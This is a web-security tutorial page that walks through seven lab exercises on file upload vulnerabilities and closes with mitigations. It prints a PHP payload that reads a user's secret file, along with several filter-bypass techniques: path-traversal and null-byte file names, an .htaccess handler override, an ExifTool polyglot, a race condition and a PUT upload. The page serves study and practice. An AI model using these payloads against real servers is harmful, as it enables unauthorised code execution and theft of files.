[Home](../README.md) / [All topics](README.md) / Files and server

# File upload vulnerabilities

> **In plain words:** A harmful file is accepted as if it were a normal one.

"Upload your profile picture!" says the site. It never said the picture couldn't be a tiny program. Let's see how carefully it checks.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [How uploads are sent](#how-uploads-are-sent) · [Labs](#labs) · [Other risks](#other-risks) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (7)</b></summary>

1. [No restrictions](#lab-no-restrictions)
2. [Content-Type check](#lab-content-type-check)
3. [Upload with path traversal](#lab-upload-with-path-traversal)
4. [Blocked extensions](#lab-blocked-extensions)
5. [Disguised extension](#lab-disguised-extension)
6. [Polyglot file](#lab-polyglot-file)
7. [Race condition](#lab-race-condition)

</details>

## So, what is it?

A site lets users upload files without checking them properly.

## Impact: why should you care?

It all depends on what the site forgets to check:

It depends on what the site fails to check (size, type, name or content) and what it does with the file afterwards.

- **Web shell:** a server-side script gives the attacker control of the server.
- **Overwritten files:** a file with the same name replaces an important one.
- **Wrong location:** with directory traversal, the file lands in another folder.
- **Denial of service:** very large files fill the disk.

## How uploads are sent

| Content type | Used for |
|---|---|
| `application/x-www-form-urlencoded` | Short text, such as a name or address |
| `multipart/form-data` | Files, such as images and PDFs |

## Labs

One small PHP file is all you need. You'll use it in every lab.

The goal in every lab is to read `/home/carlos/secret`. Save this as `exploit.php`:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

### Lab: No restrictions

**Your goal:** Read the secret that belongs to `carlos`.

**The method:** Nothing is checked, so upload the program and open it.

**Let's do it, step by step**

1. Log in and upload `exploit.php` as your avatar.
2. Open `/files/avatars/exploit.php`.
3. Copy the secret and submit it.

### Lab: Content-Type check

**Your goal:** Read the secret that belongs to `carlos`.

**The method:** The site believes the type written in the request, and you can change it.

**Let's do it, step by step**

1. Upload `exploit.php`. Only images are allowed.
2. Send the upload request to Repeater and change the file's type to `Content-Type: image/jpeg`.
3. Open the file and submit the secret.

### Lab: Upload with path traversal

**Your goal:** Read the secret that belongs to `carlos`.

**The method:** The avatar folder shows PHP as text. Place the file one level higher, where it runs.

**Let's do it, step by step**

1. Upload `exploit.php` and open it. You see the code, not the result.
2. In Repeater, change the name. The slash is encoded so that it isn't removed:

```http
Content-Disposition: form-data; name="avatar"; filename="..%2fexploit.php"
```

3. Open `/files/avatars/..%2fexploit.php`, which is the same as `/files/exploit.php`.
4. Submit the secret.

### Lab: Blocked extensions

**Your goal:** Read the secret that belongs to `carlos`.

**The method:** `.php` is blocked, but you may upload an Apache settings file that turns a new ending into PHP.

**Let's do it, step by step**

1. Upload a file named `.htaccess` with content type `text/plain` and this content:

```apache
AddType application/x-httpd-php .l33t
```

2. Upload the PHP file again as `exploit.l33t`.
3. Open `/files/avatars/exploit.l33t` and submit the secret.

### Lab: Disguised extension

**Your goal:** Read the secret that belongs to `carlos`.

**The method:** The check sees `.jpg` at the end, but the null byte cuts the name short when the file is saved.

**Let's do it, step by step**

1. In Repeater, change the file name to `exploit.php%00.jpg`.
2. The reply says that `exploit.php` was uploaded.
3. Open it and submit the secret.

**Other disguises to try:**

```text
exploit.php.jpg
exploit.php.
exploit%2Ephp
exploit.asp;.jpg
exploit.asp%00.jpg
exploit.p.phphp
```

### Lab: Polyglot file

**Your goal:** Read the secret that belongs to `carlos`.

**The method:** The site checks that the content really is an image. A polyglot is both: a real picture with PHP hidden in its comment.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Take any JPG and add the code to its metadata with ExifTool:

```bash
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" image.jpg -o polyglot.php
```

2. Upload `polyglot.php`.
3. Open it. Among the image data, find the text between `START` and `END`.
4. Submit the secret.

### Lab: Race condition

**Your goal:** Read the secret that belongs to `carlos`.

**The method:** The file is saved first and checked a moment later. Open it in that moment.

**Let's do it, step by step**

1. Prepare two requests in Repeater: the upload of `exploit.php` and `GET /files/avatars/exploit.php`.
2. Copy the `GET` request several times and put all tabs in one group.
3. Choose **Send group in parallel**. Turbo Intruder also works.
4. One reply contains the secret. If not, try again.

**Uploads from a URL:** the file may go to a randomly named folder. If the name comes from a weak function, such as PHP's `uniqid()`, it may be guessed. A larger file, with the code first and padding after it, gives you more time.

## Other risks

- **Stored XSS:** HTML and SVG files can contain scripts.
- **XXE:** Office and other XML-based files may be parsed on the server.
- **PUT requests:** some servers accept files this way even without an upload page:

```http
PUT /images/exploit.php HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-httpd-php
Content-Length: 49

<?php echo file_get_contents('/path/to/file'); ?>
```

## Mitigation: how do we fix it?

Now you're the one checking the parcels:

- Allow only a fixed list of file extensions.
- Reject names that contain folder parts such as `../`.
- Rename uploaded files.
- Move files to permanent storage only after all checks pass.
- Use a proven framework for uploads.

---

### Before you go

You've disguised a program in at least five ways. Next, a cabinet that nobody locked.

Previous: [File inclusion (LFI and RFI)](29-file-inclusion.md) | Next: [Directory listing](31-directory-listing.md)
